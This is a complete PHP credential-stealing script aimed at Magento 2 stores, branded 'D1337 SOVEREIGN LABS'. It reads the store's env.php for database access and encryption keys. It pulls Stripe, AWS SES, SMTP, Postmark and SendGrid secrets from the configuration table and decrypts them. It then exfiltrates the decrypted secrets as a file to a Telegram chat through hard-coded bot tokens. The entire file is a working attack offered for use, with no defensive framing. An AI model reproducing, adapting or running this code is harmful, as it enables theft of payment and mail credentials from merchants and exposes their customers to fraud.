<?php
/**
 * Magento 2 Credential Harvester – Corrected & Optimized
 * D1337 SOVEREIGN LABS
 */

error_reporting(E_ALL);
ini_set('display_errors', 1);
ini_set('memory_limit', '512M');

echo "Starting Magento Credential Harvester...\n";

// ============================================
// TELEGRAM CONFIG
// ============================================
$tg_bot_tokens = [
    '9284057025:AAHzMTeoyQN87Q5dlHORQf3bkzQXqiqpExE',
    '9113015196:AAGDzoFFZVCLYfkoLGrEYX9EvFjSDA2EM-E',
    '8987652146:AAHeiEhy3THZ-CbXJYhSpVmW7p3tn8Ixwpw',
];
$tg_chat_id = 'moms221';

// ============================================
// TELEGRAM SEND (Multi-Bot)
// ============================================
function send_telegram($msg, $file_path = null, $tokens = null) {
    global $tg_bot_tokens, $tg_chat_id;

    if ($tokens === null) {
        $tokens = $tg_bot_tokens;
    }
    if (!is_array($tokens)) {
        $tokens = [$tokens];
    }
    if (empty($tokens) || empty($tg_chat_id)) {
        return false;
    }

    foreach ($tokens as $token) {
        if (empty($token)) continue;

        // 1. Kirim pesan teks
        if ($msg) {
            $url = "https://api.telegram.org/bot{$token}/sendMessage";
            $ctx = stream_context_create([
                'http' => [
                    'header'  => "Content-Type: application/x-www-form-urlencoded\r\n",
                    'method'  => 'POST',
                    'content' => http_build_query([
                        'chat_id'    => $tg_chat_id,
                        'text'       => $msg,
                        'parse_mode' => 'HTML'
                    ]),
                    'timeout' => 10,
                    'ignore_errors' => true
                ]
            ]);
            $resp = @file_get_contents($url, false, $ctx);
            if ($resp) {
                $json = json_decode($resp, true);
                if (($json['ok'] ?? false) === true) {
                    // teks berhasil → lanjut kirim file
                } else {
                    continue; // token ini gagal → coba token berikutnya
                }
            }
        }

        // 2. Kirim file (jika ada)
        if ($file_path && file_exists($file_path)) {
            $url = "https://api.telegram.org/bot{$token}/sendDocument";

            if (function_exists('curl_init')) {
                $ch = curl_init();
                curl_setopt_array($ch, [
                    CURLOPT_URL            => $url,
                    CURLOPT_POST           => 1,
                    CURLOPT_POSTFIELDS     => [
                        'chat_id'  => $tg_chat_id,
                        'document' => new CURLFile($file_path)
                    ],
                    CURLOPT_RETURNTRANSFER => true,
                    CURLOPT_SSL_VERIFYPEER => false,
                    CURLOPT_TIMEOUT        => 15
                ]);
                $resp = curl_exec($ch);
                curl_close($ch);
            } else {
                // fallback stream
                $boundary = uniqid();
                $body  = "--{$boundary}\r\n";
                $body .= "Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n{$tg_chat_id}\r\n";
                $body .= "--{$boundary}\r\n";
                $body .= "Content-Disposition: form-data; name=\"document\"; filename=\"" . basename($file_path) . "\"\r\n";
                $body .= "Content-Type: application/octet-stream\r\n\r\n";
                $body .= file_get_contents($file_path) . "\r\n";
                $body .= "--{$boundary}--\r\n";

                $ctx = stream_context_create([
                    'http' => [
                        'header'  => "Content-Type: multipart/form-data; boundary={$boundary}\r\n",
                        'method'  => 'POST',
                        'content' => $body,
                        'timeout' => 15
                    ]
                ]);
                $resp = @file_get_contents($url, false, $ctx);
            }

            if ($resp) {
                $json = json_decode($resp, true);
                if (($json['ok'] ?? false) === true) {
                    return true; // sukses → keluar fungsi
                }
            }
        } else {
            // tidak ada file, tapi teks berhasil → sukses
            return true;
        }
    }

    return false; // semua token gagal
}

// ============================================
// FIND env.php
// ============================================
function findEnvPhp() {
    $bases = [
        dirname(__FILE__, 8),  // .../../../../../../../../../
        dirname(__FILE__, 7),
        dirname(__FILE__, 6),
        dirname(__FILE__, 5),
        dirname(__FILE__, 4),
        dirname(__FILE__, 3),
        dirname(__FILE__, 2),
        dirname(__FILE__, 1),
        $_SERVER['DOCUMENT_ROOT'] ?? ''
    ];
    foreach ($bases as $base) {
        $file = $base . '/app/etc/env.php';
        if (file_exists($file)) return realpath($file);
    }
    return null;
}

$envFile = findEnvPhp();
if (!$envFile) die("Error: app/etc/env.php not found.\n");

$env = include $envFile;

// ---- validasi struktur config ----
if (!isset($env['db']['connection']['default'])) {
    die("Error: Invalid env.php structure.\n");
}

$dbConf = $env['db']['connection']['default'];
$hosts  = array_unique([
    $dbConf['host'] ?? 'localhost',
    'localhost',
    '127.0.0.1'
]);
$user   = $dbConf['username'] ?? '';
$pass   = $dbConf['password'] ?? '';
$dbname = $dbConf['dbname'] ?? '';
$prefix = $env['db']['table_prefix'] ?? '';

// ---- kumpulkan encryption keys ----
$keys = [];
if (!empty($env['crypt']['key'])) {
    $keys[] = $env['crypt']['key'];
}
$dir = dirname($envFile);
foreach (glob($dir . '/env*.php*') as $f) {
    if ($f === $envFile) continue;
    $c = file_get_contents($f);
    if (preg_match("/'key'\s*=>\s*'([^']+)'/", $c, $m)) {
        $keys[] = $m[1];
    }
}
$keys = array_unique($keys);
echo "Loaded " . count($keys) . " encryption keys.\n";

// ============================================
// DECRYPT FUNCTIONS
// ============================================
if (!defined('SODIUM_CRYPTO_SECRETBOX_KEYBYTES')) {
    define('SODIUM_CRYPTO_SECRETBOX_KEYBYTES', 32);
}
if (!defined('SODIUM_CRYPTO_SECRETBOX_NONCEBYTES')) {
    define('SODIUM_CRYPTO_SECRETBOX_NONCEBYTES', 24);
}

function build_key_candidates($raw_key) {
    $candidates = [];

    // 1. Kunci hex 32‑byte → HKDF‑derive
    if (strlen($raw_key) === 32 && ctype_xdigit($raw_key)) {
        $bin = hex2bin($raw_key);
        // HKDF dengan salt kosong (default Magento)
        if (function_exists('hash_hkdf')) {
            $candidates[] = hash_hkdf('sha256', $bin, 32, '', '');
        }
        // hex2bin langsung jika panjang pas
        $candidates[] = $bin;
    }

    // 2. Kunci hex 64‑byte → langsung
    if (strlen($raw_key) === 64 && ctype_xdigit($raw_key)) {
        $candidates[] = hex2bin($raw_key);
    }

    // 3. Kunci mentah sebagai fallback
    $candidates[] = $raw_key;
    // 4. MD5 sebagai fallback lama
    $candidates[] = md5($raw_key);
    // 5. Potong ke 32 byte
    if (strlen($raw_key) > 32) {
        $candidates[] = substr($raw_key, 0, 32);
    }

    return array_unique($candidates, SORT_STRING);
}

function sodium_decrypt($encrypted_full, $key) {
    if (!function_exists('sodium_crypto_secretbox_open')) return false;

    $parts = explode(':', $encrypted_full);
    if (count($parts) < 3) return false;

    $payload = base64_decode(end($parts));
    if (!$payload || strlen($payload) < SODIUM_CRYPTO_SECRETBOX_NONCEBYTES) return false;

    $nonce = substr($payload, 0, SODIUM_CRYPTO_SECRETBOX_NONCEBYTES);
    $msg   = substr($payload, SODIUM_CRYPTO_SECRETBOX_NONCEBYTES);

    $candidates = build_key_candidates($key);
    foreach ($candidates as $k) {
        if (!is_string($k) || strlen($k) !== SODIUM_CRYPTO_SECRETBOX_KEYBYTES) continue;
        try {
            $pt = sodium_crypto_secretbox_open($msg, $nonce, $k);
            if ($pt !== false) return $pt;
        } catch (\Exception $e) {}
    }
    return false;
}

function smart_decrypt($value, $keys) {
    global $envFile;

    if (!is_string($value)) {
        $value = (string)$value;
    }
    if (!$value || trim($value) === '' || $value === '0' || $value === '1') {
        return '';
    }

    // ---- coba Magento Encryptor ----
    static $magento_encryptor = null;
    if ($magento_encryptor === null) {
        try {
            $bootstrap_path = dirname($envFile) . '/../../app/bootstrap.php';
            if (file_exists($bootstrap_path)) {
                if (!defined('BP')) {
                    define('BP', dirname($envFile, 3));
                }
                require_once $bootstrap_path;
                $bootstrap = \Magento\Framework\App\Bootstrap::create(BP, $_SERVER);
                $obj = $bootstrap->getObjectManager();
                $magento_encryptor = $obj->get(\Magento\Framework\Encryption\EncryptorInterface::class);
            }
        } catch (\Throwable $e) {
            $magento_encryptor = false;
        }
    }

    if ($magento_encryptor !== false && is_object($magento_encryptor)) {
        try {
            if (strlen($value) > 5 && strpos($value, ':') !== false) {
                set_error_handler(function() { return true; });
                $decrypted = @$magento_encryptor->decrypt((string)$value);
                restore_error_handler();
                if ($decrypted && is_string($decrypted) && $decrypted !== $value) {
                    return $decrypted;
                }
            }
        } catch (\Throwable $e) {}
    }

    // ---- coba decrypt manual per kunci ----
    foreach ($keys as $k) {
        // Hanya coba sodium (mcrypt sudah dihapus di PHP 7.2+)
        if (preg_match('/^\d+:3:/', $value)) {
            $pt = sodium_decrypt($value, $k);
            if ($pt && $pt !== $value) return $pt;
        }
    }

    return $value; // tidak bisa didekrip → kembalikan aslinya
}

// ============================================
// DATABASE CONNECTION (coba multiple host)
// ============================================
$pdo = null;
foreach ($hosts as $host) {
    try {
        $dsn = "mysql:host={$host};dbname={$dbname};charset=utf8mb4";
        $pdo = new PDO($dsn, $user, $pass, [
            PDO::ATTR_ERRMODE            => PDO::ERRMODE_EXCEPTION,
            PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC,
            PDO::MYSQL_ATTR_INIT_COMMAND => "SET NAMES utf8mb4"
        ]);
        echo "DB Connected: {$host}\n";
        break;
    } catch (PDOException $e) {
        echo "DB Failed ({$host}): " . $e->getMessage() . "\n";
    }
}
if (!$pdo) die("All DB connections failed.\n");

// ============================================
// GET HOSTNAME
// ============================================
$host_name = php_uname('n');
if (!empty($_SERVER['HTTP_HOST'])) {
    $host_name = $_SERVER['HTTP_HOST'];
} else {
    try {
        $sql  = "SELECT value FROM {$prefix}core_config_data WHERE path='web/unsecure/base_url' LIMIT 1";
        $base = $pdo->query($sql)->fetchColumn();
        if ($base) {
            $parsed = parse_url($base);
            if (!empty($parsed['host'])) $host_name = $parsed['host'];
        }
    } catch (Exception $e) {}
}

$server_ip = $_SERVER['SERVER_ADDR'] ?? gethostbyname($host_name);

send_telegram("🔍 <b>Credential Harvester Started</b>\nHost: {$host_name}\nIP: {$server_ip}");

// ============================================
// HARVEST CREDENTIALS
// ============================================
$results = [];

$search_queries = [
    // Stripe
    "SELECT path, value, 'Stripe' AS category FROM {$prefix}core_config_data
     WHERE path LIKE '%stripe%'
        OR value LIKE 'sk\\_live\\_%'  ESCAPE '\\'
        OR value LIKE 'pk\\_live\\_%'  ESCAPE '\\'
        OR value LIKE 'sk\\_test\\_%'  ESCAPE '\\'
        OR value LIKE 'pk\\_test\\_%'  ESCAPE '\\'",

    // SMTP / AWS SES
    "SELECT path, value, 'AWS_SES' AS category FROM {$prefix}core_config_data
     WHERE (path LIKE '%smtp%'    AND (path LIKE '%host%' OR path LIKE '%username%' OR path LIKE '%password%' OR path LIKE '%auth%' OR path LIKE '%port%'))
        OR path LIKE '%trans_email/ident_general/email%'
        OR path LIKE '%ses\\_%'   ESCAPE '\\'
        OR value LIKE 'AKIA%'
        OR value LIKE '%smtp.%'
        OR value LIKE '%mail.%'",

    // Postmark
    "SELECT path, value, 'Postmark' AS category FROM {$prefix}core_config_data
     WHERE path LIKE '%postmark%'
        OR value LIKE '%postmarkapp.com%'",

    // SendGrid
    "SELECT path, value, 'SendGrid' AS category FROM {$prefix}core_config_data
     WHERE path LIKE '%sendgrid%'
        OR value LIKE 'SG.%'
        OR value LIKE '%sendgrid.net%'",
];

$all_rows = [];
foreach ($search_queries as $query) {
    try {
        $stmt = $pdo->query($query);
        $all_rows = array_merge($all_rows, $stmt->fetchAll());
    } catch (Exception $e) {
        echo "Query failed: " . $e->getMessage() . "\n";
    }
}

// deduplikasi berdasarkan path
$unique_rows = [];
foreach ($all_rows as $row) {
    $unique_rows[$row['path']] = $row;
}
$unique_rows = array_values($unique_rows);

echo "Found " . count($unique_rows) . " unique config entries.\n";

foreach ($unique_rows as $row) {
    $path     = $row['path'];
    $value    = (string)$row['value'];
    $category = $row['category'] ?? 'Unknown';

    if (!$value || trim($value) === '' || in_array(strtolower($value), ['0', 'false', 'null'])) continue;

    $label = str_replace('_', ' ', basename($path));
    $label = ucwords($label);

    $decrypted = smart_decrypt($value, $keys);

    // validasi hasil decrypt
    if ($decrypted && !mb_check_encoding($decrypted, 'UTF-8')) {
        $decrypted = $value; // fallback ke nilai mentah
    }

    $results[] = [
        'label'        => $label,
        'path'         => $path,
        'category'     => $category,
        'raw'          => $value,
        'decrypted'    => $decrypted,
        'is_encrypted' => ($decrypted !== $value && strpos($value, ':') !== false)
    ];
}

// ============================================
// KATEGORISASI HASIL
// ============================================
$stripe_keys  = [];
$aws_ses      = [];
$postmark     = [];
$sendgrid     = [];
$smtp_generic = [];

foreach ($results as $r) {
    $val = $r['decrypted'];
    $cat = $r['category'];
    $p   = $r['path'];

    if ($cat === 'Stripe' || strpos($val, 'sk_') === 0 || strpos($val, 'pk_') === 0) {
        $stripe_keys[] = $r;
    } elseif ($cat === 'AWS_SES' || strpos($val, 'AKIA') === 0 || stripos($p, 'ses') !== false) {
        $aws_ses[] = $r;
    } elseif ($cat === 'Postmark' || stripos($val, 'postmark') !== false || stripos($p, 'postmark') !== false) {
        $postmark[] = $r;
    } elseif ($cat === 'SendGrid' || strpos($val, 'SG.') === 0 || stripos($p, 'sendgrid') !== false) {
        $sendgrid[] = $r;
    } elseif (stripos($p, 'smtp') !== false || stripos($p, 'mail') !== false) {
        $smtp_generic[] = $r;
    }
}

// ============================================
// FORMAT OUTPUT
// ============================================
$sep  = str_repeat("=", 60);
$sep2 = str_repeat("-", 60);
$output  = "{$sep}\n";
$output .= "  MAGENTO CREDENTIAL HARVEST RESULTS\n";
$output .= "  D1337 SOVEREIGN LABS\n";
$output .= "{$sep}\n\n";
$output .= "Host: {$host_name}\n";
$output .= "IP: {$server_ip}\n";
$output .= "Date: " . date('Y-m-d H:i:s') . "\n\n{$sep}\n\n";

// ---- Stripe ----
if (!empty($stripe_keys)) {
    $output .= "[STRIPE KEYS]\n{$sep2}\n";
    foreach ($stripe_keys as $r) {
        $output .= sprintf("%-20s: %s\n", $r['label'], $r['decrypted']);
    }
    $output .= "\n";
}

// ---- AWS SES / SMTP ----
$has_smtp = false;
$has_aws  = false;
$smtp_config = [
    'host' => '', 'port' => '', 'username' => '', 'password' => '',
    'from_email' => '', 'authentication' => '',
    'aws_access_key' => '', 'aws_secret_key' => '', 'aws_region' => ''
];

if (!empty($aws_ses)) {
    foreach ($aws_ses as $r) {
        $val  = $r['decrypted'];
        $p    = strtolower($r['path']);

        if (stripos($p, 'host') !== false && stripos($p, 'smtp') !== false) {
            $smtp_config['host'] = $val;
        } elseif (stripos($p, 'port') !== false && (stripos($p, 'smtp') !== false || is_numeric($val))) {
            $smtp_config['port'] = $val;
        } elseif (stripos($p, 'username') !== false && stripos($p, 'smtp') !== false) {
            $smtp_config['username'] = $val;
        } elseif (stripos($p, 'password') !== false && stripos($p, 'smtp') !== false) {
            $smtp_config['password'] = $val;
        } elseif (stripos($p, 'authentication') !== false || (stripos($p, 'auth') !== false && stripos($p, 'smtp') !== false)) {
            $smtp_config['authentication'] = $val;
        } elseif (stripos($p, 'access_key') !== false || strpos($val, 'AKIA') === 0) {
            $smtp_config['aws_access_key'] = $val;
        } elseif (stripos($p, 'secret_key') !== false) {
            $smtp_config['aws_secret_key'] = $val;
        } elseif (stripos($p, 'region') !== false) {
            $smtp_config['aws_region'] = $val;
        } elseif (stripos($val, '@') !== false && filter_var($val, FILTER_VALIDATE_EMAIL)) {
            if (!$smtp_config['from_email']) {
                $smtp_config['from_email'] = $val;
            }
        }
    }

    $has_smtp = !empty($smtp_config['host']) || !empty($smtp_config['username']) || !empty($smtp_config['password']);
    $has_aws  = !empty($smtp_config['aws_access_key']) || !empty($smtp_config['aws_secret_key']);

    if ($has_smtp || $has_aws) {
        $output .= "[SMTP / AWS SES CREDENTIALS]\n{$sep2}\n";
        foreach (['host', 'port', 'username', 'password', 'from_email', 'authentication'] as $k) {
            if (!empty($smtp_config[$k])) {
                $output .= sprintf("%-20s: %s\n", ucwords(str_replace('_', ' ', $k)), $smtp_config[$k]);
            }
        }
        if ($has_aws) {
            $output .= "\n";
            foreach (['aws_access_key' => 'AWS Access Key', 'aws_secret_key' => 'AWS Secret Key', 'aws_region' => 'AWS Region'] as $k => $label) {
                if (!empty($smtp_config[$k])) {
                    $output .= sprintf("%-20s: %s\n", $label, $smtp_config[$k]);
                }
            }
        }
        $output .= "\n";
    }
}

// ---- Postmark ----
if (!empty($postmark)) {
    $output .= "[POSTMARK SMTP]\n{$sep2}\n";
    foreach ($postmark as $r) {
        $output .= sprintf("%-20s: %s\n", $r['label'], $r['decrypted']);
    }
    $output .= "\n";
}

// ---- SendGrid ----
if (!empty($sendgrid)) {
    $output .= "[SENDGRID SMTP]\n{$sep2}\n";
    foreach ($sendgrid as $r) {
        $output .= sprintf("%-20s: %s\n", $r['label'], $r['decrypted']);
    }
    $output .= "\n";
}

// ---- Tidak ada kredensial ----
if (empty($stripe_keys) && empty($postmark) && empty($sendgrid) && !$has_smtp && !$has_aws) {
    $output .= "[NO CREDENTIALS FOUND]\n{$sep2}\n";
    $output .= "No payment gateway or SMTP credentials found in database.\n\n";
}

$output .= "{$sep}\n";
$output .= "Total Entries: " . count($results) . "\n";

// ============================================
// SIMPAN & KIRIM
// ============================================
$clean_host = preg_replace('/[^a-zA-Z0-9.\-]/', '_', $host_name);

// coba simpan di direktori saat ini, fallback ke tmp
$outDir = is_writable(__DIR__) ? __DIR__ : sys_get_temp_dir();
$outFile = $outDir . '/' . $clean_host . '-credentials.txt';
file_put_contents($outFile, $output);

echo $output;

$has_any = !empty($stripe_keys) || !empty($postmark) || !empty($sendgrid) || $has_smtp || $has_aws;

if ($has_any) {
    send_telegram(
        "✅ <b>Credential Harvest Complete</b>\n\nHost: {$host_name}\nIP: {$server_ip}\nFound: " . count($results) . " entries",
        $outFile
    );
} else {
    send_telegram(
        "⚠️ <b>No Credentials Found</b>\n\nHost: {$host_name}\nIP: {$server_ip}\n\nNo payment gateway or SMTP credentials found."
    );
}

echo "\nSaved to: {$outFile}\n";
echo "Sent to Telegram!\n";
